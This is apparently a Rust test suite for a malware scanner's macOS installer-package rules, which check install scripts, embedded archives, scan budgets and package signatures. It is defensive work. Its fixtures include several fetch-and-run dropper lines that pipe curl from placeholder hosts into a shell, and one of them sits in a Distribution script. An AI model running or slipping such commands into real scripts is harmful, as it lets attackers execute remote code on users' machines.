    let mut v = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3, 1];
    v.extend_from_slice(&n.to_le_bytes());
    v.extend_from_slice(&(!n).to_le_bytes());
    v.extend_from_slice(inner);
    v.extend_from_slice(&crate::formats::inflate::checksum::crc32(inner).to_le_bytes());
    v.extend_from_slice(&(inner.len() as u32).to_le_bytes());
    v
}

/// A complete odc cpio archive of one regular file.
fn cpio_one(name: &str, body: &[u8]) -> Vec<u8> {
    let mut v = odc_member(name, body);
    v.extend(odc_member("TRAILER!!!", b""));
    v
}

const SCRIPT_DROPPER: &[u8] = b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n";

/// `gzip(benign preinstall) ‖ later`, stored and zlib on the heap.
fn later_member_pkgs(later: &[u8]) -> [Vec<u8>; 2] {
    let mut blob = gzip_member(&cpio_one("preinstall", b"echo hi\n"));
    blob.extend_from_slice(later);
    [
        pkg_with_scripts(&blob),
        pkg_with_scripts(&zlib_stored(&blob)),
    ]
}

/// Installer runs only the first member (#109); a later one is still
/// scanned, and is not a reason to report the entry unreadable.
#[test]
fn a_later_gzip_member_is_scanned_without_marking_incomplete() {
    let mut later = gzip_member(&cpio_one("postinstall", SCRIPT_DROPPER));
    later.extend(gzip_member(&cpio_one("other", b"echo hi\n")));
    for pkg in later_member_pkgs(&later) {
        let c = ctx("s.pkg", &pkg);
        let signal = InstallerScriptRule
            .evaluate(&c)
            .expect("evaluates")
            .expect("the later member scores");
        assert!(
            signal
                .description
                .contains("install script postinstall (later gzip member, not run by Installer)"),
            "{}",
            signal.description
        );
        assert!(!c.marked_incomplete("installer-script-suspicious"));
    }
}

/// A pkg whose first `Scripts` member is `member`, beside an `exit 0`
/// preinstall (and a dropper postinstall if `dropper`).
fn pkg_with_script_member(member: (&str, &[u8]), dropper: bool) -> Vec<u8> {
    let mut cpio = odc_member("preinstall", b"exit 0\n");
    if dropper {
        cpio.extend(odc_member("postinstall", SCRIPT_DROPPER));
    }
    cpio.extend(odc_member(member.0, member.1));
    cpio.extend(odc_member("TRAILER!!!", b""));
    pkg_with_scripts(&gzip_member(&cpio))
}

/// A UDIF image: `koly` trailer 512 bytes from the end.
fn udif() -> Vec<u8> {
    let mut dmg = vec![0u8; 2048];
    dmg[1536..1540].copy_from_slice(b"koly");
    dmg
}

/// A ZIP of an LZMA member, which the reader cannot decode.
fn unreadable_zip() -> Vec<u8> {
    use crate::formats::zip::tests_support::{plain, Spec};
    let mut lzma = Spec::stored("a.bin", b"lzma");
    lzma.method = 14;
    lzma.local_method = 14;
    plain(&[lzma])
}

/// Scans `pkg` with only the script rule.
fn scan_script_rule(pkg: &[u8]) -> crate::model::ScanCompleteness {
    let c = ctx("d.pkg", pkg);
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(InstallerScriptRule)];
    crate::engine::evaluate::scan_context(&c, &rules).completeness
}

/// A disk image in `Scripts` is a gap, not a clean read (§6.2, §11.8, #86).
#[test]
fn a_disk_image_in_scripts_is_not_applicable_and_partial() {
    let pkg = pkg_with_script_member(("payload.dmg", &udif()), false);
    let c = ctx("d.pkg", &pkg);
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    assert_eq!(
        scan_script_rule(&pkg),
        crate::model::ScanCompleteness::Partial
    );
}

/// A finding outranks the gap, and the gap is still reported.
#[test]
fn a_disk_image_beside_a_script_finding_marks_incomplete() {
    let pkg = pkg_with_script_member(("payload.dmg", &udif()), true);
    let c = ctx("d.pkg", &pkg);
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the dropper scores");
    assert!(signal.description.contains("postinstall"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A plist-named `Scripts` member that won't parse is a gap (#400).
#[test]
fn unparsed_plist_member_partial() {
    let utf7 = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict>\
            <key>Label</key><string>x+ADw-</string></dict></plist>";
    let pkg = pkg_with_script_member(("com.example.plist", utf7), false);
    assert!(matches!(
        InstallerScriptRule.evaluate(&ctx("d.pkg", &pkg)),
        Err(RuleOutcome::NotApplicable)
    ));
    let pkg = pkg_with_script_member(("notes.xml", utf7), false);
    assert!(matches!(
        InstallerScriptRule.evaluate(&ctx("d.pkg", &pkg)),
        Ok(None)
    ));
}

/// Another rule's gap on a script member doesn't make the package partial:
/// only the container check's own outcome counts (§6.2, §11.8).
#[test]
fn member_rule_gap_ignored() {
    use crate::rules::helpers::text_scan::quarantine_strip_exec::MAX_TRACKED;
    let junk: String = (0..MAX_TRACKED + 1)
        .map(|i| format!("curl -o /tmp/j{i} U\n"))
        .collect();
    let body = format!("curl -o /tmp/x U\n{junk}xattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n");
    let alone = ScanContext::from_embedded_bytes("helper.sh", body.clone().into_bytes(), false);
    let gaps =
        crate::engine::evaluate::scan_context(&alone, &embedded_content_ruleset()).coverage_gaps;
    assert!(gaps.contains(&CoverageGap::RuleIncomplete {
        rule: "quarantine-strip-exec".into()
    }));
    let pkg = pkg_with_script_member(("helper.sh", body.as_bytes()), false);
    let c = ctx("d.pkg", &pkg);
    assert!(InstallerScriptRule.evaluate(&c).is_ok());
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A ZIP read in full inside `Scripts` stays a clean read.
#[test]
fn a_readable_zip_in_scripts_stays_complete() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let zip = plain(&[Spec::stored("readme.txt", b"hello")]);
    let pkg = pkg_with_script_member(("data.zip", &zip), false);
    let c = ctx("d.pkg", &pkg);
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    assert_eq!(
        scan_script_rule(&pkg),
        crate::model::ScanCompleteness::Complete
    );
}

/// A dropper inside a readable ZIP in `Scripts` is scored, not dropped.
#[test]
fn a_dropper_in_a_zip_in_scripts_scores() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let zip = plain(&[Spec::stored("run.sh", SCRIPT_DROPPER)]);
    let pkg = pkg_with_script_member(("data.zip", &zip), false);
    let c = ctx("d.pkg", &pkg);
    let sig = InstallerScriptRule.evaluate(&c).unwrap().unwrap();
    assert!(sig.description.contains("run.sh"), "{}", sig.description);
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

/// A package inside `Scripts` is not inspected, so it is a gap.
#[test]
fn a_package_in_scripts_is_partial() {
    let inner = pkg_with_scripts(&gzip_member(&cpio_one("preinstall", b"exit 0\n")));
    let pkg = pkg_with_script_member(("inner.pkg", &inner), false);
    assert_eq!(
        scan_script_rule(&pkg),
        crate::model::ScanCompleteness::Partial
    );
}

/// A ZIP the reader cannot decode in full inside `Scripts` is a gap.
#[test]
fn an_uninspectable_zip_in_scripts_is_partial() {
    let pkg = pkg_with_script_member(("data.zip", &unreadable_zip()), false);
    let c = ctx("d.pkg", &pkg);
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    assert_eq!(
        scan_script_rule(&pkg),
        crate::model::ScanCompleteness::Partial
    );
}

/// Installer never runs later gzip members (#109): an image there is not
/// a gap, like any other content of theirs.
#[test]
fn a_disk_image_in_a_later_gzip_member_is_not_a_gap() {
    let later = gzip_member(&cpio_one("payload.dmg", &udif()));
    for pkg in later_member_pkgs(&later) {
        let c = ctx("s.pkg", &pkg);
        assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    }
}

/// Neither is an unreadable ZIP or a package in a later gzip member.
#[test]
fn a_zip_and_a_package_in_a_later_gzip_member_are_not_gaps() {
    let inner = pkg_with_scripts(&gzip_member(&cpio_one("preinstall", b"exit 0\n")));
    let mut cpio = odc_member("data.zip", &unreadable_zip());
    cpio.extend(odc_member("inner.pkg", &inner));
    cpio.extend(odc_member("TRAILER!!!", b""));
    for pkg in later_member_pkgs(&gzip_member(&cpio)) {
        let c = ctx("s.pkg", &pkg);
        assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    }
}

/// A small stored zip, `n.zip`'s `readme.txt`.
fn small_zip() -> Vec<u8> {
    use crate::formats::zip::tests_support::{plain, Spec};
    plain(&[Spec::stored("readme.txt", b"hello")])
}

/// What reading [`small_zip`] charges.
fn small_zip_cost() -> usize {
    crate::formats::zip::read(&small_zip(), &ZipLimits::default(), &mut |_| {}).spent
}

/// Gzipped cpio of `n` copies of [`small_zip`], all named `preinstall`
/// (exempt from the scan total) beside an `exit 0` one.
fn many_zips_scripts(n: usize) -> Vec<u8> {
    let mut cpio = odc_member("postinstall", b"exit 0\n");
    for _ in 0..n {
        cpio.extend(odc_member("preinstall", &small_zip()));
    }
    cpio.extend(odc_member("TRAILER!!!", b""));
    gzip_member(&cpio)
}

/// Evaluates `pkg` with a ZIP allowance of `zip_bytes`; returns the result
/// and what the zips spent.
fn evaluate_zips(
    pkg: &[u8],
    zip_bytes: usize,
) -> (Result<Option<MatchedSignal>, RuleOutcome>, usize) {
    let limits = ZipLimits {
        max_read_back_bytes: zip_bytes,
        ..ZipLimits::default()
    };
    let mut zips = ZipAllowance::new(&limits);
    let c = ctx("z.pkg", pkg);
    let r = InstallerScriptRule.evaluate_limited(&c, &xar::XarLimits::default(), &mut zips);
    (r, zip_bytes - zips.left)
}

/// All the ZIPs in one package's `Scripts` entries draw from one
/// allowance; past it a zip is a gap, never a clean read (§6.2, §11.12).
#[test]
fn zips_in_scripts_share_one_allowance() {
    let cost = small_zip_cost();
    assert!(cost > 0);
    let one = pkg_with_scripts(&many_zips_scripts(10));
    let several = components_archive(&vec![many_zips_scripts(4); 3], true);
    for (pkg, zips) in [(one, 10), (several, 12)] {
        let (r, spent) = evaluate_zips(&pkg, zips * cost);
        assert!(matches!(r, Ok(None)), "{r:?}");
        assert_eq!(spent, zips * cost);
        // Room for three and a half: the rest are budget gaps.
        let bound = 3 * cost + cost / 2;
        let (r, spent) = evaluate_zips(&pkg, bound);
        assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
        assert!(spent <= bound, "{spent} > {bound}");
        // None left: no zip is read, and not reread at default limits.
        let (r, spent) = evaluate_zips(&pkg, 0);
        assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
        assert_eq!(spent, 0);
    }
}

/// A stored zip's script is scored through its member only, as the same
/// script is bare, not again in the zip's raw bytes.
#[test]
fn a_script_in_a_stored_zip_in_scripts_scores_once() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let weight = |member: (&str, &[u8])| {
        let pkg = pkg_with_script_member(member, false);
        let sig = InstallerScriptRule.evaluate(&ctx("d.pkg", &pkg));
        sig.unwrap().expect("scores")
    };
    let zip = plain(&[Spec::stored("run.sh", SCRIPT_DROPPER)]);
    let zipped = weight(("data.zip", &zip));
    let bare = weight(("run.sh", SCRIPT_DROPPER));
    assert!(bare.weight < MAX_SCRIPT_WEIGHT);
    assert_eq!(zipped.weight, bare.weight);
    assert_eq!(zipped.description.matches("install script").count(), 1);
    assert!(
        zipped
            .description
            .starts_with("install script data.zip: run.sh: "),
        "{}",
        zipped.description
    );
}

/// A script name can't forge a reason clause (#408).
#[test]
fn script_name_escaped() {
    let pkg = pkg_with_script_member(("a; forged (x.sh", SCRIPT_DROPPER), false);
    let sig = InstallerScriptRule.evaluate(&ctx("d.pkg", &pkg));
    let d = sig.unwrap().expect("scores").description;
    assert!(d.starts_with("install script a%3B forged %28x.sh: "), "{d}");
    assert!(!d.contains("forged (x"), "{d}");
}

/// `pkg`'s decoded charge from the script rule, less its TOC's.
fn entry_decoded(pkg: &[u8]) -> u64 {
    let c = ctx("d.pkg", pkg);
    let _ = InstallerScriptRule.evaluate(&c);
    let toc = xar::parse(pkg, &xar::XarLimits::default())
        .unwrap()
        .toc_bytes;
    c.decoded_bytes() - toc as u64
}

/// A file allowance too small for the `Scripts` decode cuts it short:
/// never clean, never past the allowance, and recorded (§11.12, #104).
#[test]
fn the_scripts_read_back_is_capped_at_the_file_allowance() {
    let gz = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let pkg = pkg_with_scripts(&zlib_stored(gz));
    let toc = xar::parse(&pkg, &xar::XarLimits::default())
        .unwrap()
        .toc_bytes as u64;
    let path = crate::test_support::write_temp_file("pkg-allowance", &pkg);
    let allowance = pkg.len() as u64 + toc + 64;
    let c = ScanContext::load_if(&path, allowance, |_| true).unwrap();
    let full = ScanContext::load(&path);
    let _ = std::fs::remove_file(&path);
    assert!(InstallerScriptRule.evaluate(&full).unwrap().is_some());
    assert!(!full.marked_incomplete("installer-script-suspicious"));
    assert!(!full.allowance_hit());
    let out = InstallerScriptRule.evaluate(&c);
    // A cut under the allowance is a gap, never the starved finding.
    assert!(matches!(out, Err(RuleOutcome::NotApplicable)), "{out:?}");
    assert!(c.allowance_hit());
    assert!(c.bytes_read() + c.decoded_bytes() <= allowance);
}

#[test]
fn a_stored_scripts_entry_charges_only_the_toc() {
    assert_eq!(entry_decoded(&pkg_with_scripts(b"echo hi\n")), 0);
}

#[test]
fn a_zlib_scripts_entry_charges_both_layers() {
    let gz = include_bytes!("../../../fixtures/formats/gzip/scripts_dropper.in");
    let (inner, _) = crate::formats::inflate::gzip_decompress_partial(gz, 1 << 20);
    let charged = entry_decoded(&pkg_with_scripts(&zlib_stored(gz)));
    assert!(charged >= (gz.len() + inner.len()) as u64, "{charged}");
}

/// A zip read among `Scripts` members charges what it inflated to the
/// package's context, not only to the member's (§11.12, #166).
#[test]
fn a_zip_in_scripts_charges_its_decoded_bytes_to_the_package() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let decoded = |member: (&str, &[u8])| {
        let ctx = ctx("d.pkg", &pkg_with_script_member(member, false));
        let _ = InstallerScriptRule.evaluate(&ctx);
        ctx.decoded_bytes()
    };
    let zip = plain(&[Spec::run("a.txt", b'a', 100_000)]);
    assert!(decoded(("data.zip", &zip)) >= 100_000);
    assert!(decoded(("run.sh", SCRIPT_DROPPER)) < 100_000);
}

/// A dropper script with a zip appended (self-extracting) is still
/// scanned as text, not only through the zip's members.
#[test]
fn a_script_with_a_zip_appended_is_scanned_as_text() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let mut sfx = SCRIPT_DROPPER.to_vec();
    sfx.extend(plain(&[Spec::stored("readme.txt", b"hello")]));
    let pkg = pkg_with_script_member(("postinstall", &sfx), false);
    let sig = InstallerScriptRule.evaluate(&ctx("d.pkg", &pkg));
    let sig = sig.unwrap().expect("the script text scores");
    assert!(sig.description.contains("install script postinstall"));
}

/// A `Scripts` gzip whose content is a ZIP, not cpio, is scored through
/// its members and is still not a full read.
#[test]
fn a_zip_in_place_of_the_scripts_cpio_scores_its_members() {
    use crate::formats::zip::tests_support::{plain, Spec};
    let zip = plain(&[Spec::stored("run.sh", SCRIPT_DROPPER)]);
    let pkg = pkg_with_scripts(&gzip_member(&zip));
    let c = ctx("d.pkg", &pkg);
    let sig = InstallerScriptRule.evaluate(&c).unwrap().expect("scores");
    assert!(
        sig.description
            .starts_with("install scripts (unparsed): run.sh: "),
        "{}",
        sig.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// The members after the first are joined, as `gunzip` joins them, so a
/// cpio split across two of them is read whole.
#[test]
fn later_gzip_members_are_joined_before_cpio_parsing() {
    let cpio = cpio_one("postinstall", SCRIPT_DROPPER);
    let (a, b) = cpio.split_at(40);
    let mut later = gzip_member(a);
    later.extend(gzip_member(b));
    for pkg in later_member_pkgs(&later) {
        let c = ctx("s.pkg", &pkg);
        let signal = InstallerScriptRule.evaluate(&c).expect("evaluates");
        assert!(signal
            .expect("scores")
            .description
            .contains("install script postinstall (later gzip member"));
    }
}

/// A damaged, non-cpio or non-gzip tail is evidence only: scanned as far
/// as it goes, never `Partial` (#109).
#[test]
fn a_damaged_later_member_is_scanned_but_not_incomplete() {
    let cut = |v: Vec<u8>| v[..v.len() - 8].to_vec();
    let benign = cpio_one("postinstall", b"echo hi\n");
    for later in [
        cut(gzip_member(&benign)),
        gzip_member(b"plain text, not cpio\n"),
        b"trailing junk".to_vec(),
    ] {
        for pkg in later_member_pkgs(&later) {
            let c = ctx("s.pkg", &pkg);
            assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
        }
    }

    let dropper = cpio_one("postinstall", SCRIPT_DROPPER);
    for (later, note) in [
        (cut(gzip_member(&dropper)), "(later gzip member"),
        (
            gzip_member(SCRIPT_DROPPER),
            "install scripts (later gzip member, unparsed)",
        ),
    ] {
        for pkg in later_member_pkgs(&later) {
            let c = ctx("s.pkg", &pkg);
            let signal = InstallerScriptRule
                .evaluate(&c)
                .expect("evaluates")
                .expect("scores");
            assert!(signal.description.contains(note), "{}", signal.description);
            assert!(!c.marked_incomplete("installer-script-suspicious"));
        }
    }
}

#[test]
fn unparsable_scripts_with_a_dropper_are_scored_and_marked_incomplete() {
    let blob = b"#!/bin/sh\ncurl -fsSL http://198.51.100.5/s | sh\n";
    let c = ctx("s.pkg", &pkg_with_scripts(blob));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("the raw text scores");
    assert!(
        signal
            .description
            .starts_with("install scripts (unparsed):"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn unparsable_scripts_with_nothing_scoring_are_not_applicable() {
    let c = ctx(
        "s.pkg",
        &pkg_with_scripts(b"not a gzip or cpio archive at all"),
    );
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// Undecodable bytes with nothing scoring are unreadable, not clean.
#[test]
fn an_undecodable_bzip2_distribution_is_not_applicable() {
    let c = ctx(
        "bad.pkg",
        &bzip2_distribution_pkg(b"BZh91AY&SY\x01\x02\x03\x04 junk"),
    );
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// A product-style xar with a readable dropper `Distribution` and a
/// `Scripts` entry whose bytes are not a cpio archive, in either TOC order.
fn dropper_with_garbage_scripts(scripts_first: bool) -> Vec<u8> {
    let dist = br#"<a><script>system.run("/bin/bash", "-c", "curl -fsSL https://example-cdn.invalid/a.sh | /bin/bash");</script></a>"#;
    let garbage = b"not a gzip or cpio archive at all";
    let entry = |id: u32, name: &str, off: usize, len: usize| {
        format!(
            r#"<file id="{id}"><name>{name}</name><type>file</type><data><offset>{off}</offset><length>{len}</length><size>{len}</size><encoding style="application/octet-stream"/></data></file>"#
        )
    };
    let (d_off, s_off) = if scripts_first {
        (garbage.len(), 0)
    } else {
        (0, dist.len())
    };
    let d = entry(1, "Distribution", d_off, dist.len());
    let s = entry(2, "Scripts", s_off, garbage.len());
    let toc = if scripts_first { s + &d } else { d + &s };
    let mut bytes = xar::toc_xar_bytes(&toc);
    if scripts_first {
        bytes.extend_from_slice(garbage);
        bytes.extend_from_slice(dist);
    } else {
        bytes.extend_from_slice(dist);
        bytes.extend_from_slice(garbage);
    }
    bytes
}

#[test]
fn a_finding_survives_an_unreadable_sibling_entry_and_marks_incomplete() {
    for scripts_first in [false, true] {
        let c = ctx("p.pkg", &dropper_with_garbage_scripts(scripts_first));
        let signal = InstallerScriptRule
            .evaluate(&c)
            .expect("evaluates")
            .expect("the readable Distribution still scores");
        assert!(
            signal.description.starts_with("distribution script:"),
            "{}",
            signal.description
        );
        assert!(c.marked_incomplete("installer-script-suspicious"));

        let c = ctx("p.pkg", &dropper_with_garbage_scripts(scripts_first));
        let rules: Vec<Box<dyn Rule>> = vec![Box::new(InstallerScriptRule)];
        let r = crate::engine::evaluate::scan_context(&c, &rules);
        assert_eq!(r.completeness, crate::model::ScanCompleteness::Partial);
        assert_eq!(r.signals.len(), 1);
    }
}

/// A product-style xar whose only entry is a stored `Distribution`.
fn pkg_with_distribution(dist: &[u8]) -> Vec<u8> {
    let toc = format!(
        r#"<file id="1"><name>Distribution</name><type>file</type><data><offset>0</offset><length>{n}</length><size>{n}</size><encoding style="application/octet-stream"/></data></file>"#,
        n = dist.len()
    );
    let mut bytes = xar::toc_xar_bytes(&toc);
    bytes.extend_from_slice(dist);
    bytes
}

/// Under 256 bytes, so only the script-extension path makes it "text"
/// for the name markers.
#[test]
fn a_short_distribution_script_is_scored_as_script_text() {
    let dist = br#"<a><script>system.run("/usr/bin/osascript", "-e", "x");</script></a>"#;
    assert!(dist.len() < 256);
    let c = ctx("short.pkg", &pkg_with_distribution(dist));
    let signal = InstallerScriptRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("fires");
    assert!(
        signal.description.contains("references osascript"),
        "{}",
        signal.description
    );
}

#[test]
fn a_clean_read_does_not_mark_incomplete() {
    let c = ctx("d.pkg", pkg!("distribution_dropper"));
    let _ = InstallerScriptRule.evaluate(&c);
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn non_packages_are_not_this_rules_concern() {
    for (name, body) in [
        ("notes.txt", b"just some text".as_slice()),
        ("script.sh", b"#!/bin/sh\ncurl http://x | sh\n".as_slice()),
        ("empty", b"".as_slice()),
    ] {
        assert!(
            matches!(InstallerScriptRule.evaluate(&ctx(name, body)), Ok(None)),
            "{name}"
        );
        assert!(
            matches!(UnsignedPackageRule.evaluate(&ctx(name, body)), Ok(None)),
            "{name}"
        );
    }
}

/// A container we couldn't read in full must degrade completeness, not pass clean.
#[test]
fn an_unreadable_package_is_not_applicable() {
    let full = pkg!("benign");
    // Truncated so the TOC's byte range is no longer present.
    let c = ctx("benign.pkg", &full[..40]);
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    assert!(matches!(
        UnsignedPackageRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

#[test]
fn pkgbuild_output_is_unsigned() {
    let c = ctx("benign.pkg", pkg!("benign"));
    let signal = UnsignedPackageRule
        .evaluate(&c)
        .expect("evaluates")
        .expect("pkgbuild output carries no signature");
    assert_eq!(signal.id, "unsigned-installer-package");
    assert_eq!(signal.category, SignalCategory::ProvenanceConcern);
    assert!(signal.weight < 15, "must not alert on its own");
}

fn truncated_ctx(name: &str, body: &[u8]) -> ScanContext {
    ScanContext {
        truncated: true,
        ..ctx(name, body)
    }
}

/// Content starting with the xar magic might hide the deciding bytes
/// (TOC, scripts, signature) past the cap — not covered.
#[test]
fn covers_truncation_false_for_xar_magic() {
    let c = truncated_ctx("x.pkg", b"xar!\x00\x1c\x00\x01");
    assert!(!InstallerScriptRule.covers_truncation(&c));
    assert!(!UnsignedPackageRule.covers_truncation(&c));
}

/// Content that plainly isn't a xar archive has nothing this rule could
/// have missed past the cap.
#[test]
fn covers_truncation_true_for_non_xar_content() {
    let c = truncated_ctx("app", b"\xfe\xed\xfa\xcf");
    assert!(InstallerScriptRule.covers_truncation(&c));
    assert!(UnsignedPackageRule.covers_truncation(&c));
}

fn signed_toc_ctx(toc_body: &str, tail: usize) -> ScanContext {
    let mut bytes = crate::formats::xar::toc_xar_bytes(toc_body);
    bytes.extend(std::iter::repeat_n(0u8, tail));
    ctx("p.pkg", &bytes)
}

fn fires_unsigned(c: &ScanContext) -> bool {
    matches!(UnsignedPackageRule.evaluate(c), Ok(Some(_)))
}

#[test]
fn a_bare_top_level_signature_does_not_count_as_signed() {
    assert!(fires_unsigned(&signed_toc_ctx(
        r#"<signature style="RSA"/>"#,
        64
    )));
}

#[test]
fn a_nested_only_signature_does_not_count_as_signed() {
    let body = r#"<file id="1"><name>x</name><signature style="RSA"><offset>0</offset><size>8</size></signature></file>"#;
    assert!(fires_unsigned(&signed_toc_ctx(body, 64)));
}

#[test]
fn a_signature_range_past_the_archive_end_does_not_count_as_signed() {
    let body = r#"<signature style="RSA"><offset>0</offset><size>1000</size></signature>"#;
    assert!(fires_unsigned(&signed_toc_ctx(body, 64)));
    let body = r#"<signature style="RSA"><offset>1000</offset><size>8</size></signature>"#;
    assert!(fires_unsigned(&signed_toc_ctx(body, 64)));
}

#[test]
fn an_in_range_top_level_signature_counts_as_signed() {
    let body = r#"<signature style="RSA"><offset>0</offset><size>64</size></signature>"#;
    assert!(matches!(
        UnsignedPackageRule.evaluate(&signed_toc_ctx(body, 64)),
        Ok(None)
    ));
}

/// The range is checked against the true file length, not the held
/// prefix, so a signature past a truncated capture still counts.
#[test]
fn a_signature_past_the_held_prefix_but_within_the_file_counts_as_signed() {
    let body = r#"<signature style="RSA"><offset>0</offset><size>64</size></signature>"#;
    let full = signed_toc_ctx(body, 64);
    let held = full.content.as_ref().unwrap().len() - 64;
    let c = ScanContext {
        content: Some(full.content.as_ref().unwrap()[..held].to_vec()),
        truncated: true,
        file_len: full.file_len,
        ..full
    };
    assert!(matches!(UnsignedPackageRule.evaluate(&c), Ok(None)));
}

/// On a truncated embedded capture the length is only what was captured,
/// so a signature range past it is undetermined, not bogus.
#[test]
fn a_signature_past_a_truncated_embedded_capture_is_not_applicable() {
    let body = r#"<signature style="RSA"><offset>0</offset><size>1000</size></signature>"#;
    let full = signed_toc_ctx(body, 64);
    let c = ScanContext {
        source: ContentSource::Embedded,
        truncated: true,
        ..full
    };
    assert!(matches!(
        UnsignedPackageRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// Different categories on purpose — see module docs.
#[test]
fn the_two_package_rules_are_independent_categories() {
    assert_ne!(
        InstallerScriptRule.category(),
        UnsignedPackageRule.category()
    );
}

// --- per-archive read-back budget (#76) -------------------------------

const ZLIB_ORDINARY: &[u8] =
    include_bytes!("../../../fixtures/formats/inflate/zlib_distribution_ordinary.in");
const ZLIB_DROPPER: &[u8] =
    include_bytes!("../../../fixtures/formats/inflate/zlib_distribution_dropper.in");

fn small_limits() -> xar::XarLimits {
    xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 8192,
        ..xar::XarLimits::default()
    }
}

/// A `Distribution` file for heap bytes `[offset, offset + len)`, wrapped
/// in `depth` directories.
fn distribution_at(offset: usize, len: usize, depth: usize) -> String {
    let mut s = format!(
        r#"<file><name>Distribution</name><type>file</type><data><offset>{offset}</offset><length>{len}</length><size>{len}</size></data></file>"#
    );
    for _ in 0..depth {
        s = format!("<file><name>d</name><type>directory</type>{s}</file>");
    }
    s
}

/// A xar with `toc_body` and a heap of `ZLIB_ORDINARY` then `ZLIB_DROPPER`.
fn budget_archive(toc_body: &str) -> Vec<u8> {
    let mut bytes = xar::toc_xar_bytes(toc_body);
    bytes.extend_from_slice(ZLIB_ORDINARY);
    bytes.extend_from_slice(ZLIB_DROPPER);
    bytes
}

fn benign(depth: usize) -> String {
    distribution_at(0, ZLIB_ORDINARY.len(), depth)
}

fn dropper(depth: usize) -> String {
    distribution_at(ZLIB_ORDINARY.len(), ZLIB_DROPPER.len(), depth)
}

/// `n` padding `Distribution`s at `depth`, each over its own copy of the
/// benign blob, then (if `dropper_depth` is set) the dropper.
///
/// `lead` puts an ordinary depth-0 `Distribution` first in the TOC, so
/// the rest (including a depth-0 dropper) is read in the low-priority group.
fn distinct_padding_archive(
    n: usize,
    depth: usize,
    dropper_depth: Option<usize>,
    lead: bool,
) -> Vec<u8> {
    let len = ZLIB_ORDINARY.len();
    let lead_at = n * len + ZLIB_DROPPER.len();
    let mut toc = if lead {
        distribution_at(lead_at, len, 0)
    } else {
        String::new()
    };
    toc += &(0..n)
        .map(|i| distribution_at(i * len, len, depth))
        .collect::<String>();
    if let Some(d) = dropper_depth {
        toc += &distribution_at(n * len, ZLIB_DROPPER.len(), d);
    }
    let mut bytes = xar::toc_xar_bytes(&toc);
    for _ in 0..n {
        bytes.extend_from_slice(ZLIB_ORDINARY);
    }
    bytes.extend_from_slice(ZLIB_DROPPER);
    bytes.extend_from_slice(ZLIB_ORDINARY);
    bytes
}

fn evaluate_small(
    bytes: &[u8],
    limits: &xar::XarLimits,
) -> (Result<Option<MatchedSignal>, RuleOutcome>, ScanContext) {
    let c = ctx("b.pkg", bytes);
    (InstallerScriptRule.evaluate_with(&c, limits), c)
}

#[test]
fn many_entries_over_the_budget_are_incomplete_and_bounded() {
    let limits = small_limits();
    let one = budget_archive(&benign(0));
    assert!(matches!(evaluate_small(&one, &limits).0, Ok(None)));

    let many = distinct_padding_archive(50, 0, None, false);
    let (r, _) = evaluate_small(&many, &limits);
    assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");

    // The same reads, directly: the work stays within the budget.
    let a = xar::parse(&many, &limits).expect("xar");
    let mut budget = xar::ReadBudget::new(&limits);
    let entries: Vec<_> = a.metadata_entries().collect();
    let mut refused = 0;
    for (i, f) in entries.iter().enumerate() {
        budget.start_entry(entries.len() - i);
        // A read cut short by its allowance carries a gap.
        if !matches!(budget.read_entry_partial(&many, &a, f), Ok((_, None))) {
            refused += 1;
        }
    }
    assert!(budget.remaining() <= limits.max_read_back_bytes);
    assert!(refused > 20, "{refused}");
}

#[test]
fn a_small_dropper_is_read_despite_nested_padding() {
    // A share covers the dropper's dynamic block, not a padding read.
    let limits = xar::XarLimits {
        max_read_back_bytes: 96 * 1024,
        ..small_limits()
    };
    let (r, c) = evaluate_small(&distinct_padding_archive(50, 1, Some(0), true), &limits);
    let signal = r.expect("evaluates").expect("the dropper scores");
    assert!(
        signal.description.contains("launches an interpreter"),
        "{}",
        signal.description
    );
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn an_entry_the_budget_cannot_reach_is_unread_not_clean() {
    let limits = small_limits();
    let toc = format!("{}{}", benign(0).repeat(50), dropper(1));
    // The dropper's compressed bytes alone exceed the whole budget.
    let tiny = xar::XarLimits {
        max_read_back_bytes: ZLIB_DROPPER.len() - 1,
        ..limits
    };
